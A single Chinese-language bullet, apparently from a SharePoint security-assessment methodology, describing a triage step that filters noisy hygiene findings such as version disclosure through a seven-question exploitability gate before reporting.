- **`triage-validation`**：SharePoint 场会产生大量“看起来像发现项”的卫生类噪声（FormDigest 签发、版本泄露、扩展名阻止列表怪癖）。链原语：在报告前让每个 SP 发现项通过 7-Question Gate；大多数仅版本泄露的发现项在没有配套 CVE PoC 时，会在“这在本场上真的可利用吗”这一关被淘汰。
